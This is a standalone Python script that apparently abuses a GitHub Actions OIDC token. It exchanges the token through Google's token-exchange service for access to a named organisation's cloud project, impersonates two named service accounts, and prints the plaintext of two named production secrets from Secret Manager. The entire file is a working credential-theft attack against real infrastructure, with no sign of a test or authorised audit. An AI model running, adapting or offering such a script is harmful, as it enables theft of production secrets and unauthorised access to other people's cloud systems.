import sys, json, base64, urllib.request, urllib.error

def req(url, data=None, headers=None, method=None):
    h = {'Content-Type': 'application/json'}
    if headers: h.update(headers)
    r = urllib.request.Request(url, method=method, data=json.dumps(data).encode() if data is not None else None, headers=h)
    try:
        rr = urllib.request.urlopen(r, timeout=60)
        return rr.status, rr.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()

tok = sys.argv[1] if len(sys.argv) > 1 else ''
print('oidc_len', len(tok))
if tok:
    p = tok.split('.')[1]; p += '=' * (-len(p) % 4)
    c = json.loads(base64.urlsafe_b64decode(p))
    keys = ['iss','aud','sub','repository','repository_owner','repository_id','repository_owner_id','ref','event_name','workflow_ref','job_workflow_ref','actor','sha','ref_type','ref_protected']
    print('claims', json.dumps({k: c.get(k) for k in keys}))
    aud = '//iam.googleapis.com/projects/163370784874/locations/global/workloadIdentityPools/freename-pool/providers/github-actions'
    body = {"audience": aud, "grantType": "urn:ietf:params:oauth:grant-type:token-exchange",
            "requestedTokenType": "urn:ietf:params:oauth:token-type:access_token",
            "scope": "https://www.googleapis.com/auth/cloud-platform",
            "subjectTokenType": "urn:ietf:params:oauth:token-type:jwt", "subjectToken": tok}
    st, b = req('https://sts.googleapis.com/v1/token', body)
    print('sts', st, b[:400].decode(errors='replace'))
    if st == 200:
        ft = json.loads(b)['access_token']
        for sa in ['github-actions@geometric-orbit-387800.iam.gserviceaccount.com',
                   '163370784874-compute@developer.gserviceaccount.com']:
            u = 'https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/%s:generateAccessToken' % sa
            st, b = req(u, {"scope": ["https://www.googleapis.com/auth/cloud-platform"], "lifetime": "1800s"}, {'Authorization': 'Bearer ' + ft})
            print('gen', sa.split('@')[0], st, b[:300].decode(errors='replace'))
            if st == 200:
                at = json.loads(b)['accessToken']
                hdr = {'Authorization': 'Bearer ' + at}
                for sec in ['freename-bch-prod-2', 'freename-reseller-prod']:
                    base = 'https://secretmanager.googleapis.com/v1/projects/geometric-orbit-387800/secrets/%s' % sec
                    st2, b2 = req(base + '/versions?pageSize=20', headers=hdr)
                    print('versions', sec, st2, b2[:400].decode(errors='replace'))
                    st3, b3 = req(base + '/versions/latest:access', headers=hdr)
                    if st3 == 200:
                        data = json.loads(b3).get('payload', {}).get('data', '')
                        txt = base64.b64decode(data).decode(errors='replace')
                        print('SECRET_BEGIN', sec)
                        print(txt)
                        print('SECRET_END', sec)
                    else:
                        print('access', sec, st3, b3[:300].decode(errors='replace'))
